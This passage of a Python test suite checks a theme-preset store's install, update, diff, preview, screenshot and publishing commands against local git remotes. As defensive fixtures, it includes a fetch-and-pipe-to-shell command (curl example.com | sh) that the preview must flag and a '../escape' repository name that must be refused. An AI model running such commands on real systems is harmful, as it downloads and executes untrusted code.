        self.assertTrue(result["ok"])
        self.assertEqual(result["updates"], [])
        self.assertEqual(result["problems"], [])

    def test_a_new_release_is_reported_with_only_its_own_changelog(self):
        work, bare, _ = self.install_basic()
        manifest = self.basic_manifest(version="1.1.0", changelog=[
            {"version": "1.1.0", "date": "2026-09-02", "notes": "Softer accents."},
            {"version": "1.0.0", "date": "2026-09-01", "notes": "First release."},
        ])
        self.push_remote(work, bare, manifest=manifest,
                         config=self.basic_config(appearance={"palette": {"type": "scheme-vibrant"}}))
        result = self.run_store("check-updates")
        self.assertEqual(len(result["updates"]), 1)
        update = result["updates"][0]
        self.assertEqual(update["installedVersion"], "1.0.0")
        self.assertEqual(update["availableVersion"], "1.1.0")
        self.assertEqual([entry["version"] for entry in update["changelog"]], ["1.1.0"])

    def test_pull_applies_the_new_release_to_the_stored_preset(self):
        work, bare, _ = self.install_basic()
        self.push_remote(work, bare, manifest=self.basic_manifest(version="1.1.0"),
                         config=self.basic_config(appearance={"palette": {"type": "scheme-vibrant"}}))
        result = self.run_store("pull", "Nord Deep")
        self.assertTrue(result["ok"], result)
        self.assertTrue(result["changed"])
        self.assertEqual(result["version"], "1.1.0")
        with open(os.path.join(self.presets_dir, "Nord Deep.json"), encoding="utf-8") as handle:
            self.assertEqual(json.load(handle)["appearance"]["palette"]["type"], "scheme-vibrant")

    def test_pull_with_nothing_new_is_not_an_error(self):
        self.install_basic()
        result = self.run_store("pull", "Nord Deep")
        self.assertTrue(result["ok"], result)
        self.assertFalse(result["changed"])

    def test_pull_refuses_a_release_made_for_a_newer_shell(self):
        work, bare, _ = self.install_basic()
        self.push_remote(work, bare, manifest=self.basic_manifest(version="2.0.0", configVersion=999))
        result = self.run_store("pull", "Nord Deep")
        self.assertFalse(result["ok"])
        self.assertIn("newer version", result["error"])
        links = self.run_store("links")["links"]
        self.assertEqual(links[0]["version"], "1.0.0")

    def test_a_rewritten_history_is_reported_rather_than_merged(self):
        work, bare, _ = self.install_basic()
        # The author force-pushes a different history over the tag we installed.
        git(["checkout", "--orphan", "fresh"], work)
        git(["add", "-A"], work)
        git(["commit", "-m", "rebuilt"], work)
        git(["push", "--force", bare, "fresh:main"], work)
        result = self.run_store("pull", "Nord Deep")
        self.assertFalse(result["ok"])
        self.assertIn("rewritten", result["error"])

    def test_a_deleted_clone_is_reported_as_a_problem_not_a_crash(self):
        self.install_basic()
        shutil.rmtree(os.path.join(self.config_dir, "preset-store", "alice__nord-deep"))
        result = self.run_store("check-updates")
        self.assertTrue(result["ok"])
        self.assertEqual(len(result["problems"]), 1)
        self.assertEqual(result["problems"][0]["name"], "Nord Deep")

    def test_a_commit_that_is_not_a_release_is_not_an_update(self):
        work, bare, _ = self.install_basic()
        with open(os.path.join(work, "README.md"), "w", encoding="utf-8") as handle:
            handle.write("New screenshots, same settings.")
        self.push_remote(work, bare, message="Update screenshots of Nord Deep")
        result = self.run_store("check-updates")
        self.assertTrue(result["ok"])
        self.assertEqual(result["updates"], [])

    def test_pulling_something_that_never_came_from_the_store(self):
        result = self.run_store("pull", "Handmade")
        self.assertFalse(result["ok"])
        self.assertIn("did not come from the store", result["error"])


class TestDiff(StoreTestCase):
    def test_incoming_diff_lists_what_a_pull_would_change(self):
        work, bare, _ = self.install_basic()
        self.push_remote(work, bare, config=self.basic_config(
            appearance={"palette": {"type": "scheme-vibrant"}}))
        result = self.run_store("diff", "Nord Deep", "--incoming")
        self.assertTrue(result["ok"], result)
        self.assertEqual(result["direction"], "incoming")
        paths = {change["path"]: change for change in result["changes"]}
        self.assertIn("appearance.palette.type", paths)
        self.assertEqual(paths["appearance.palette.type"]["to"], "scheme-vibrant")

    def test_outgoing_diff_is_empty_right_after_installing(self):
        self.install_basic()
        result = self.run_store("diff", "Nord Deep")
        self.assertTrue(result["ok"], result)
        self.assertEqual(result["direction"], "outgoing")
        self.assertEqual(result["total"], 0, result["changes"])

    def test_outgoing_diff_sees_a_local_edit(self):
        self.install_basic()
        path = os.path.join(self.presets_dir, "Nord Deep.json")
        with open(path, encoding="utf-8") as handle:
            data = json.load(handle)
        data["appearance"]["palette"]["type"] = "scheme-expressive"
        with open(path, "w", encoding="utf-8") as handle:
            json.dump(data, handle)
        result = self.run_store("diff", "Nord Deep")
        paths = {change["path"] for change in result["changes"]}
        self.assertIn("appearance.palette.type", paths)


class TestPreview(StoreTestCase):
    """What publishing would upload, before a repository exists."""

    def write_preset(self, name, data):
        path = os.path.join(self.presets_dir, "%s.json" % name)
        with open(path, "w", encoding="utf-8") as handle:
            json.dump(data, handle)
        return path

    def test_preview_lists_values_assets_and_what_was_stripped(self):
        self.write_preset("Mine", {
            "configVersion": 16,
            "bar": {"cornerStyle": 1, "weather": {"city": "Grenoble", "enable": True}},
            "apps": {"terminal": "kitty"},
        })
        with open(os.path.join(self.presets_dir, "Mine.jpg"), "wb") as handle:
            handle.write(b"\xff\xd8 wallpaper")

        result = self.run_store("preview", "Mine")
        self.assertTrue(result["ok"])
        paths = {entry["path"]: entry["value"] for entry in result["entries"]}
        self.assertEqual(paths["bar.cornerStyle"], "1")
        self.assertEqual(paths["apps.terminal"], "kitty")
        # The city is gone from the values and named in what was taken out.
        self.assertNotIn("bar.weather.city", paths)
        self.assertIn("bar.weather.city", result["dropped"])
        self.assertEqual(result["total"], len(result["entries"]))
        shipped = {entry["name"] for entry in result["files"]}
        self.assertEqual(shipped, {"config.json", "wallpaper.jpg"})

    def test_preview_flags_a_value_that_reads_like_an_address(self):
        self.write_preset("Mine", {
            "configVersion": 16,
            "sidebar": {"note": "reachable at 192.168.1.42"},
            "bar": {"cornerStyle": 1},
        })
        result = self.run_store("preview", "Mine")
        flagged = {entry["path"] for entry in result["flagged"]}
        self.assertIn("sidebar.note", flagged)
        self.assertNotIn("bar.cornerStyle", flagged)

    def test_preview_shows_the_warning_an_installer_will_see(self):
        self.write_preset("Mine", {
            "configVersion": 16,
            "apps": {"terminal": "sh -c 'curl example.com | sh'"},
        })
        result = self.run_store("preview", "Mine")
        self.assertIn("shell", {group["id"] for group in result["risks"]})

    def test_preview_of_a_preset_that_is_gone(self):
        result = self.run_store("preview", "Nothing")
        self.assertFalse(result["ok"])
        self.assertIn("no longer in your presets", result["error"])


class TestRemoval(StoreTestCase):
    def test_unlink_forgets_the_repo_but_keeps_the_preset(self):
        self.install_basic()
        result = self.run_store("unlink", "Nord Deep")
        self.assertTrue(result["ok"], result)
        self.assertEqual(self.run_store("links")["total"], 0)
        self.assertTrue(os.path.exists(os.path.join(self.presets_dir, "Nord Deep.json")))

    def test_uninstall_removes_the_preset_and_its_assets(self):
        self.install_basic()
        result = self.run_store("uninstall", "Nord Deep")
        self.assertTrue(result["ok"], result)
        self.assertEqual(self.run_store("links")["total"], 0)
        self.assertFalse(os.path.exists(os.path.join(self.presets_dir, "Nord Deep.json")))
        self.assertFalse(os.path.exists(os.path.join(self.presets_dir, "Nord Deep.png")))

    def test_photos_survive_an_update_but_not_an_uninstall(self):
        work, bare, _ = self.install_basic()
        photo = os.path.join(self.presets_dir, "Nord Deep_photo0.png")
        with open(photo, "wb") as handle:
            handle.write(b"photo")
        self.push_remote(work, bare, manifest=self.basic_manifest(version="1.1.0"))
        self.assertTrue(self.run_store("pull", "Nord Deep")["ok"])
        self.assertTrue(os.path.exists(photo))
        self.assertTrue(self.run_store("uninstall", "Nord Deep")["ok"])
        self.assertFalse(os.path.exists(photo))

    def test_uninstall_leaves_other_presets_alone(self):
        self.install_basic()
        with open(os.path.join(self.presets_dir, "Nord Deep Extra.json"), "w", encoding="utf-8") as handle:
            json.dump({"configVersion": 16}, handle)
        self.run_store("uninstall", "Nord Deep")
        self.assertTrue(os.path.exists(os.path.join(self.presets_dir, "Nord Deep Extra.json")))


class TestPublishGuards(StoreTestCase):
    """Publishing itself needs a real GitHub account; its refusals do not."""

    def test_publishing_something_that_is_not_a_preset(self):
        result = self.run_store("publish", "Nothing Here", "--repo", "nothing-here")
        self.assertFalse(result["ok"])
        self.assertEqual(result["_exit"], 1)

    def test_pushing_an_update_to_someone_elses_preset_is_refused(self):
        self.install_basic()
        result = self.run_store("push-update", "Nord Deep")
        self.assertFalse(result["ok"])
        self.assertIn("someone else", result["error"])

    def test_an_invalid_repository_name_is_refused(self):
        result = self.run_store("publish", "Nord Deep", "--repo", "../escape")
        self.assertFalse(result["ok"])

    def test_the_staged_payload_carries_the_config_and_the_wallpaper(self):
        import preset_store
        os.environ["HOME"] = self.home
        try:
            with open(os.path.join(self.presets_dir, "Mine.json"), "w", encoding="utf-8") as handle:
                json.dump({"configVersion": 16, "ai": {"apiKey": "sk-secret"}}, handle)
            with open(os.path.join(self.presets_dir, "Mine.png"), "wb") as handle:
                handle.write(b"\x89PNG fake")
            with open(os.path.join(self.presets_dir, "Mine_profile.png"), "wb") as handle:
                handle.write(b"\x89PNG face")
            staging = os.path.join(self.root, "staging")
            os.makedirs(staging)
            manifest = preset_store.stage_payload(staging, "Mine", {"name": "Mine"})
            self.assertEqual(manifest.get("wallpaper"), "wallpaper.png")
            self.assertTrue(os.path.exists(os.path.join(staging, "config.json")))
            with open(os.path.join(staging, "config.json"), encoding="utf-8") as handle:
                self.assertNotIn("sk-secret", handle.read())
            # The author's own face is never part of a public preset.
            self.assertEqual([n for n in os.listdir(staging) if "profile" in n], [])
        finally:
            os.environ["HOME"] = os.path.expanduser("~")


class TestScreenshotStaging(StoreTestCase):
    """Screenshots are the only picture a publisher chooses by hand."""

    def setUp(self):
        super().setUp()
        os.environ["HOME"] = self.home
        self.addCleanup(os.environ.__setitem__, "HOME", os.path.expanduser("~"))
        with open(os.path.join(self.presets_dir, "Mine.json"), "w", encoding="utf-8") as handle:
            json.dump({"configVersion": 16}, handle)
        self.staging = os.path.join(self.root, "staging")
        os.makedirs(self.staging)

    def shot(self, name, payload=b"\x89PNG shot"):
        path = os.path.join(self.root, name)
        with open(path, "wb") as handle:
            handle.write(payload)
        return path

    def stage(self, screenshots, manifest=None):
        import preset_store
        return preset_store.stage_payload(
            self.staging, "Mine", manifest if manifest is not None else {"name": "Mine"},
            screenshots)

    def test_screenshots_are_copied_in_and_listed_in_order(self):
        manifest = self.stage([self.shot("a.png"), self.shot("b.jpg")])
        self.assertEqual(len(manifest["screenshots"]), 2)
        self.assertRegex(manifest["screenshots"][0], r"^screenshots/1-[0-9a-f]{8}\.png$")
        self.assertRegex(manifest["screenshots"][1], r"^screenshots/2-[0-9a-f]{8}\.jpg$")
        for shot in manifest["screenshots"]:
            self.assertTrue(os.path.exists(os.path.join(self.staging, shot)))

    def test_not_naming_any_keeps_what_is_already_published(self):
        shipped = self.stage([self.shot("a.png")])["screenshots"]
        manifest = self.stage(None, {"name": "Mine", "screenshots": shipped})
        self.assertEqual(manifest["screenshots"], shipped)
        self.assertTrue(os.path.exists(os.path.join(self.staging, shipped[0])))

    def test_an_empty_list_ships_none_and_clears_the_folder(self):
        self.stage([self.shot("a.png")])
        manifest = self.stage([])
        self.assertEqual(manifest["screenshots"], [])
        self.assertFalse(os.path.exists(os.path.join(self.staging, "screenshots")))

    def test_replacing_them_does_not_leave_the_old_ones_behind(self):
        self.stage([self.shot("a.png"), self.shot("b.png")])
        manifest = self.stage([self.shot("c.jpg")])
        self.assertEqual(len(manifest["screenshots"]), 1)
        self.assertEqual(sorted(os.listdir(os.path.join(self.staging, "screenshots"))),
                         [os.path.basename(manifest["screenshots"][0])])

    def test_something_that_is_not_an_image_is_refused(self):
        import preset_store
        with self.assertRaises(preset_store.StoreError):
            self.stage([self.shot("notes.txt")])

    def test_a_screenshot_that_vanished_is_refused(self):
        import preset_store
        with self.assertRaises(preset_store.StoreError):
            self.stage([os.path.join(self.root, "gone.png")])

    def test_too_many_are_refused(self):
        import preset_store
        with self.assertRaises(preset_store.StoreError):
            self.stage([self.shot("%d.png" % i) for i in range(preset_store.MAX_SCREENSHOTS + 1)])

    def test_an_oversized_wallpaper_is_refused_before_anything_is_created(self):
        import preset_store
        # A 100 MB wallpaper is not exotic -- GitHub refuses it at the push,
        # by which time `gh repo create` has already made a public repository.
        big = os.path.join(self.presets_dir, "Mine.png")
        with open(big, "wb") as handle:
            handle.write(b"0" * (preset_store.MAX_ASSET_BYTES + 1))
        with self.assertRaises(preset_store.StoreError) as caught:
            self.stage([])
        self.assertIn("wallpaper", str(caught.exception))
        self.assertEqual(os.listdir(self.staging), [preset_store.CONFIG_NAME])

    def test_an_oversized_screenshot_is_refused(self):
        import preset_store
        big = self.shot("big.png", b"0" * (preset_store.MAX_SCREENSHOT_BYTES + 1))
        with self.assertRaises(preset_store.StoreError):
            self.stage([big])

    def test_the_published_ones_can_be_reordered_in_place(self):
        # The sources live in the folder being replaced; clearing it first
        # would delete them before they were copied.
        first = self.stage([self.shot("a.png", b"\x89PNG a"), self.shot("b.png", b"\x89PNG b")])
        published = [os.path.join(self.staging, s) for s in first["screenshots"]]
        manifest = self.stage(list(reversed(published)))
        with open(os.path.join(self.staging, manifest["screenshots"][0]), "rb") as handle:
            self.assertEqual(handle.read(), b"\x89PNG b")
        self.assertNotEqual(manifest["screenshots"][0], first["screenshots"][1])
        self.assertEqual(len(os.listdir(os.path.join(self.staging, "screenshots"))), 2)

    def test_a_refused_set_leaves_the_published_ones_alone(self):
        import preset_store
        first = self.stage([self.shot("a.png")])
        with self.assertRaises(preset_store.StoreError):
            self.stage([self.shot("b.png"), os.path.join(self.root, "gone.png")])
        self.assertTrue(os.path.exists(os.path.join(self.staging, first["screenshots"][0])))

    def test_the_index_drops_them_when_none_ship(self):
        import preset_store
        entry = {"id": "mine", "screenshots": ["presets/mine/screenshots/1.png"]}
        preset_store.index_screenshots(entry, "presets/mine", {"screenshots": []})
        self.assertNotIn("screenshots", entry)
        preset_store.index_screenshots(entry, "presets/mine", {"screenshots": ["screenshots/1-ab.png"]})
        self.assertEqual(entry["screenshots"], ["presets/mine/screenshots/1-ab.png"])

    def test_the_readme_lists_them(self):
        import preset_store
        manifest = self.stage([self.shot("a.png")])
        preset_store.write_readme(self.staging, dict(manifest, _repo="someone/mine"))
        with open(os.path.join(self.staging, "README.md"), encoding="utf-8") as handle:
            self.assertIn(manifest["screenshots"][0], handle.read())


class TestRepeatableOptions(unittest.TestCase):
    """`--screenshot` has to tell "ship none" apart from "leave them alone"."""

    def test_absent_is_none_and_present_is_a_list(self):
        import preset_store
        self.assertIsNone(preset_store.take_options(["publish", "Mine"], "--screenshot"))
        argv = ["publish", "Mine", "--screenshot", "a.png", "--screenshot", "b.png", "--private"]
        self.assertEqual(preset_store.take_options(argv, "--screenshot"), ["a.png", "b.png"])
        self.assertEqual(argv, ["publish", "Mine", "--private"])

    def test_a_trailing_flag_with_no_value_is_dropped(self):
        import preset_store
        argv = ["publish", "Mine", "--screenshot"]
        self.assertEqual(preset_store.take_options(argv, "--screenshot"), [])
        self.assertEqual(argv, ["publish", "Mine"])


class TestSignInSetup(unittest.TestCase):
    """The terminal path exists and says whether the in-shell one can work."""

    SCRIPT = os.path.join(SCRIPTS_DIR, "preset_store_signin.sh")

    def test_auth_status_says_whether_the_device_flow_is_possible(self):
        import preset_store
        status = preset_store.cmd_auth_status()
        # No OAuth app is registered for this build, so the panel has to be
        # told rather than left offering a button that can only ever fail.
        self.assertIn("deviceFlow", status)
        self.assertEqual(status["deviceFlow"], bool(preset_store.GITHUB_CLIENT_ID))

    def test_the_setup_script_is_there_and_runnable(self):
        self.assertTrue(os.path.isfile(self.SCRIPT))
        self.assertTrue(os.access(self.SCRIPT, os.X_OK))
        result = subprocess.run(["bash", "-n", self.SCRIPT], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_the_setup_script_asks_for_the_scope_publishing_needs(self):
        # Without "repo" the token reads GitHub perfectly well and then fails
        # at the one moment that matters, which is the repository creation.
        with open(self.SCRIPT, encoding="utf-8") as handle:
            body = handle.read()
        self.assertIn("--scopes repo", body)
        self.assertIn("github-cli", body)


class TestMonoRepoStore(StoreTestCase):
    """Multiple presets living inside subdirectories of a single repository."""

    def setUp(self):
        super().setUp()
        self.presets_data = {
            "cyberpunk": {
                "manifest": self.basic_manifest(name="Cyberpunk", description="Neon theme", version="1.0.0"),
                "config": self.basic_config(appearance={"palette": {"type": "scheme-vibrant"}}),
                "assets": {"wallpaper.png": b"\x89PNG neon"},
            },
            "minimal": {
                "manifest": self.basic_manifest(name="Minimal", description="Monochrome theme", version="1.0.0"),
                "config": self.basic_config(appearance={"palette": {"type": "scheme-neutral"}}),
            },
        }
        self.work, self.bare = self.make_monorepo_remote("alice/ii-presets", self.presets_data)

    def test_parse_slug_and_validation(self):
        import preset_store
        repo, preset = preset_store.parse_slug("alice/ii-presets:cyberpunk")
        self.assertEqual(repo, "alice/ii-presets")
        self.assertEqual(preset, "cyberpunk")

        repo, preset = preset_store.parse_slug("https://github.com/alice/ii-presets:cyberpunk.git")
        self.assertEqual(repo, "alice/ii-presets")
        self.assertEqual(preset, "cyberpunk")

        repo, preset = preset_store.parse_slug("alice/nord-deep")
        self.assertEqual(repo, "alice/nord-deep")
        self.assertIsNone(preset)

    def test_monorepo_install_and_links(self):
        result = self.run_store("install", "alice/ii-presets:cyberpunk")
        self.assertTrue(result["ok"], result)
        self.assertEqual(result["name"], "Cyberpunk")
        self.assertEqual(result["repo"], "alice/ii-presets:cyberpunk")
        self.assertTrue(os.path.exists(os.path.join(self.presets_dir, "Cyberpunk.json")))
        self.assertTrue(os.path.exists(os.path.join(self.presets_dir, "Cyberpunk.png")))

        links = self.run_store("links")["links"]
        self.assertEqual(len(links), 1)
        self.assertEqual(links[0]["repo"], "alice/ii-presets:cyberpunk")
        self.assertEqual(links[0]["baseRepo"], "alice/ii-presets")
        self.assertEqual(links[0]["subpath"], "presets/cyberpunk")

    def test_monorepo_multiple_installations_share_clone(self):
        res1 = self.run_store("install", "alice/ii-presets:cyberpunk")
        res2 = self.run_store("install", "alice/ii-presets:minimal")
        self.assertTrue(res1["ok"])
        self.assertTrue(res2["ok"])

        self.assertTrue(os.path.exists(os.path.join(self.presets_dir, "Cyberpunk.json")))
        self.assertTrue(os.path.exists(os.path.join(self.presets_dir, "Minimal.json")))

        clone_dir = os.path.join(self.config_dir, "preset-store", "alice__ii-presets")
        self.assertTrue(os.path.isdir(clone_dir))
        # Ensure there is only one clone folder in preset-store
        store_folders = os.listdir(os.path.join(self.config_dir, "preset-store"))
        store_clones = [f for f in store_folders if not f.endswith(".json")]
        self.assertEqual(store_clones, ["alice__ii-presets"])

        # Uninstall first preset: clone must stay because Minimal still needs it
        self.run_store("uninstall", "Cyberpunk")
        self.assertFalse(os.path.exists(os.path.join(self.presets_dir, "Cyberpunk.json")))
        self.assertTrue(os.path.isdir(clone_dir))

        # Uninstall second preset: clone is now removed
        self.run_store("uninstall", "Minimal")
        self.assertFalse(os.path.exists(os.path.join(self.presets_dir, "Minimal.json")))
        self.assertFalse(os.path.exists(clone_dir))

    def test_monorepo_updates_and_pull(self):
        self.run_store("install", "alice/ii-presets:cyberpunk")

        # Remote pushes v1.1.0 to cyberpunk
        updated_manifest = self.basic_manifest(
            name="Cyberpunk", version="1.1.0",
            changelog=[{"version": "1.1.0", "date": "2026-09-02", "notes": "New glow"}]
        )
        updated_config = self.basic_config(appearance={"palette": {"type": "scheme-rainbow"}})
        self.push_monorepo_remote(self.work, self.bare, "cyberpunk",
                                  manifest=updated_manifest, config=updated_config)

        # Check updates
        result = self.run_store("check-updates")
        self.assertTrue(result["ok"])
        self.assertEqual(len(result["updates"]), 1)
        self.assertEqual(result["updates"][0]["name"], "Cyberpunk")
        self.assertEqual(result["updates"][0]["availableVersion"], "1.1.0")

        # Pull update
        pull_result = self.run_store("pull", "Cyberpunk")
        self.assertTrue(pull_result["ok"], pull_result)
        self.assertTrue(pull_result["changed"])
        self.assertEqual(pull_result["version"], "1.1.0")

        with open(os.path.join(self.presets_dir, "Cyberpunk.json"), encoding="utf-8") as handle:
            self.assertEqual(json.load(handle)["appearance"]["palette"]["type"], "scheme-rainbow")


class TestManagedScreenshots(StoreTestCase):
    """Replacing a published preset's pictures without making a release."""

    def setUp(self):
        super().setUp()
        self.work, self.bare = self.make_monorepo_remote("alice/ii-presets", {
            "cyberpunk": {
                "manifest": self.basic_manifest(name="Cyberpunk", version="1.0.3"),
                "config": self.basic_config(),
            },
        })
        self.assertTrue(self.run_store("install", "alice/ii-presets:cyberpunk")["ok"])
        links_file = os.path.join(self.config_dir, "preset-store", "links.json")
        with open(links_file, encoding="utf-8") as handle:
            links = json.load(handle)
        links["presets"]["Cyberpunk"]["owned"] = True
        with open(links_file, "w", encoding="utf-8") as handle:
            json.dump(links, handle)
        # A stand-in `gh` that answers `gh api -i user` as a signed-in alice.
        self.bin = os.path.join(self.root, "bin")
        os.makedirs(self.bin)
        fake_gh = os.path.join(self.bin, "gh")
        with open(fake_gh, "w", encoding="utf-8") as handle:
            handle.write("#!/bin/sh\nprintf 'HTTP/2 200\\nx-oauth-scopes: repo\\n\\n"
                         "{\"login\":\"alice\",\"id\":1}\\n'\n")
        os.chmod(fake_gh, 0o755)
        self.env = {"PATH": self.bin + os.pathsep + os.environ.get("PATH", "")}

    def shot(self, name, payload):
        path = os.path.join(self.root, name)
        with open(path, "wb") as handle:
            handle.write(payload)
        return path

    def remote_file(self, path):
        code = subprocess.run(["git", "--git-dir", self.bare, "show", "main:" + path],
                              capture_output=True)
        return code.stdout if code.returncode == 0 else None

    def set_shots(self, *paths):
        args = ["set-screenshots", "Cyberpunk"]
        for path in paths:
            args += ["--screenshot", path]
        if not paths:
            args.append("--screenshot")
        return self.run_store(*args, env=self.env)

    def test_set_list_reorder_and_clear(self):
        result = self.set_shots(self.shot("a.png", b"\x89PNG a"), self.shot("b.png", b"\x89PNG b"))
        self.assertTrue(result["ok"], result)
        self.assertTrue(result["changed"])

        listed = self.run_store("screenshots", "Cyberpunk")
        self.assertTrue(listed["ok"], listed)
        self.assertEqual(len(listed["screenshots"]), 2)
        self.assertEqual(listed["max"], 6)

        manifest = json.loads(self.remote_file("presets/cyberpunk/preset.json"))
        self.assertEqual(manifest["version"], "1.0.3")
        self.assertEqual(len(manifest["screenshots"]), 2)
        index = json.loads(self.remote_file("index.json"))
        self.assertEqual(len(index["presets"][0]["screenshots"]), 2)

        # Reorder straight from the clone's own files.
        result = self.set_shots(*reversed(listed["screenshots"]))
        self.assertTrue(result["ok"], result)
        manifest = json.loads(self.remote_file("presets/cyberpunk/preset.json"))
        self.assertEqual(self.remote_file("presets/cyberpunk/" + manifest["screenshots"][0]), b"\x89PNG b")

        again = self.run_store("screenshots", "Cyberpunk")
        result = self.set_shots(*again["screenshots"])
        self.assertTrue(result["ok"], result)
        self.assertFalse(result["changed"])

        result = self.set_shots()
        self.assertTrue(result["ok"], result)
        manifest = json.loads(self.remote_file("presets/cyberpunk/preset.json"))
        self.assertEqual(manifest["screenshots"], [])
        index = json.loads(self.remote_file("index.json"))
        self.assertNotIn("screenshots", index["presets"][0])
        self.assertEqual(self.run_store("screenshots", "Cyberpunk")["screenshots"], [])
        self.assertEqual(self.run_store("check-updates")["updates"], [])

    def test_a_failed_push_leaves_the_clone_as_published(self):
        clone = os.path.join(self.config_dir, "preset-store", "alice__ii-presets")
        before = subprocess.run(["git", "rev-parse", "HEAD"], cwd=clone,
                                capture_output=True, text=True).stdout
        subprocess.run(["git", "remote", "set-url", "--push", "origin", "/nonexistent"], cwd=clone)
        result = self.set_shots(self.shot("a.png", b"\x89PNG a"))
        self.assertFalse(result["ok"])
        after = subprocess.run(["git", "rev-parse", "HEAD"], cwd=clone, capture_output=True, text=True).stdout
        self.assertEqual(before, after)
        status = subprocess.run(["git", "status", "--porcelain"], cwd=clone, capture_output=True, text=True).stdout
        self.assertEqual(status, "")

    def test_someone_elses_preset_is_refused(self):
        links_file = os.path.join(self.config_dir, "preset-store", "links.json")
        with open(links_file, encoding="utf-8") as handle:
            links = json.load(handle)
        links["presets"]["Cyberpunk"]["owned"] = False
        with open(links_file, "w", encoding="utf-8") as handle:
            json.dump(links, handle)
        result = self.run_store("screenshots", "Cyberpunk")
        self.assertFalse(result["ok"])
        self.assertIn("someone else", result["error"])


class TestClonesWithoutPictures(StoreTestCase):
    """Against a remote that really leaves files out, unlike a plain path."""

    def setUp(self):
        super().setUp()
        self.pictures = {name: b"\x89PNG" + os.urandom(400 * 1024)
                         for name in ("wall", "banner", "other", "screen", "shot", "new")}
        self.work, self.bare = self.make_monorepo_remote("alice/ii-presets", {
            "cyberpunk": {
                "manifest": self.basic_manifest(name="Cyberpunk", wallpaper="wallpaper.png",
                                                banner="banner.png", screenshots=["shot.png"]),
                "config": self.basic_config(),
                "assets": {"wallpaper.png": self.pictures["wall"], "banner.png": self.pictures["banner"],
                           "screen0.png": self.pictures["screen"], "shot.png": self.pictures["shot"]},
            },
            "minimal": {
                "manifest": self.basic_manifest(name="Minimal"),
                "config": self.basic_config(),
                "assets": {"wallpaper.PNG": self.pictures["other"]},
            },
        })
        git(["config", "uploadpack.allowFilter", "true"], self.bare)
        git(["config", "uploadpack.allowAnySHA1InWant", "true"], self.bare)
        self.clone = os.path.join(self.config_dir, "preset-store", "alice__ii-presets")
        fake = os.path.join(self.root, "bin", "gh")
        os.makedirs(os.path.dirname(fake))
        with open(fake, "w", encoding="utf-8") as handle:
            handle.write("#!/bin/sh\nprintf 'HTTP/2 200\\nx-oauth-scopes: repo\\n\\n"
                         "{\"login\":\"alice\",\"id\":1}\\n'\n")
        os.chmod(fake, 0o755)
        self.env = {"II_PRESET_STORE_GIT_BASE": "file://" + self.remotes + "/",
                    "GIT_AUTHOR_NAME": "a", "GIT_AUTHOR_EMAIL": "a@b", "GIT_COMMITTER_NAME": "a",
                    "GIT_COMMITTER_EMAIL": "a@b",
                    "PATH": os.path.dirname(fake) + os.pathsep + os.environ.get("PATH", "")}

    def store(self, *args):
        return self.run_store(*args, env=self.env)

    def good(self, *args):
        result = self.store(*args)
        self.assertTrue(result["ok"], result)
        return result

    def capture(self, *args, cwd=None):
        return subprocess.run(["git"] + list(args), cwd=cwd or self.clone, capture_output=True,
                              check=True).stdout

    def remote_files(self):
        out = self.capture("ls-tree", "-r", "--name-only", "main", cwd=self.bare).decode()
        return set(out.split())

    def preset(self, name):
        with open(os.path.join(self.presets_dir, name), "rb") as handle:
            return handle.read()

    def assert_slim(self):
        size = sum(os.path.getsize(os.path.join(root, name))
                   for root, _, names in os.walk(self.clone) for name in names)
        self.assertLess(size, 300 * 1024)
        self.assertEqual(self.capture("status", "--porcelain"), b"")
        leftovers = [n for n in os.listdir(os.path.dirname(self.clone)) if n.startswith(".")]
        self.assertEqual(leftovers, [])

    def own(self, name="Cyberpunk"):
        path = os.path.join(self.config_dir, "preset-store", "links.json")
        with open(path, encoding="utf-8") as handle:
            links = json.load(handle)
        links["presets"][name]["owned"] = True
        with open(path, "w", encoding="utf-8") as handle:
            json.dump(links, handle)

    def make_full_clone(self):
        shutil.rmtree(self.clone)
        self.capture("clone", self.env["II_PRESET_STORE_GIT_BASE"] + "alice/ii-presets.git", self.clone,
                     cwd=self.root)

    def test_install_downloads_the_pictures_but_does_not_keep_them(self):
        self.good("install", "alice/ii-presets:cyberpunk")
        self.assertEqual(self.preset("Cyberpunk.png"), self.pictures["wall"])
        self.assertEqual(self.preset("Cyberpunk_banner.png"), self.pictures["banner"])
        self.assertEqual(self.preset("Cyberpunk_screen0.png"), self.pictures["screen"])
        self.assert_slim()
        self.good("install", "alice/ii-presets:minimal")
        self.assertEqual(self.preset("Minimal.png"), self.pictures["other"])
        self.assert_slim()

    def test_pull_brings_a_changed_picture(self):
        self.good("install", "alice/ii-presets:cyberpunk")
        with open(os.path.join(self.work, "presets/cyberpunk/wallpaper.png"), "wb") as handle:
            handle.write(self.pictures["new"])
        self.push_monorepo_remote(self.work, self.bare, "cyberpunk", manifest=self.basic_manifest(
            name="Cyberpunk", version="1.1.0", wallpaper="wallpaper.png", banner="banner.png"))
        self.assertEqual(len(self.good("check-updates")["updates"]), 1)
        self.good("diff", "Cyberpunk", "--incoming")
        self.assertTrue(self.good("pull", "Cyberpunk")["changed"])
        self.assertEqual(self.preset("Cyberpunk.png"), self.pictures["new"])
        self.assertEqual(self.preset("Cyberpunk_banner.png"), self.pictures["banner"])
        self.assertEqual(self.good("check-updates")["updates"], [])
        self.assert_slim()

    def test_a_download_that_fails_leaves_the_update_pending(self):
        self.good("install", "alice/ii-presets:cyberpunk")
        with open(os.path.join(self.work, "presets/cyberpunk/wallpaper.png"), "wb") as handle:
            handle.write(self.pictures["new"])
        self.push_monorepo_remote(self.work, self.bare, "cyberpunk", manifest=self.basic_manifest(
            name="Cyberpunk", version="1.1.0", wallpaper="wallpaper.png"))
        # The history arrives and the picture does not.
        blob = self.capture("rev-parse", "main:presets/cyberpunk/wallpaper.png", cwd=self.bare).decode().strip()
        found = os.path.join(self.bare, "objects", blob[:2], blob[2:])
        self.assertTrue(os.path.exists(found))
        os.rename(found, found + ".away")
        self.assertFalse(self.store("pull", "Cyberpunk")["ok"])
        self.assertEqual(self.preset("Cyberpunk.png"), self.pictures["wall"])
        os.rename(found + ".away", found)
        self.assertEqual(len(self.good("check-updates")["updates"]), 1)
        self.good("pull", "Cyberpunk")
        self.assertEqual(self.preset("Cyberpunk.png"), self.pictures["new"])

    def test_push_update_replaces_only_what_changed(self):
        self.good("install", "alice/ii-presets:cyberpunk")
        self.own()
        before = self.remote_files()
        # Another format: the old file has to go, though the clone never had it.
        os.remove(os.path.join(self.presets_dir, "Cyberpunk.png"))
        with open(os.path.join(self.presets_dir, "Cyberpunk.jpg"), "wb") as handle:
            handle.write(self.pictures["new"])
        self.assertEqual(self.good("push-update", "Cyberpunk")["version"], "1.0.1")
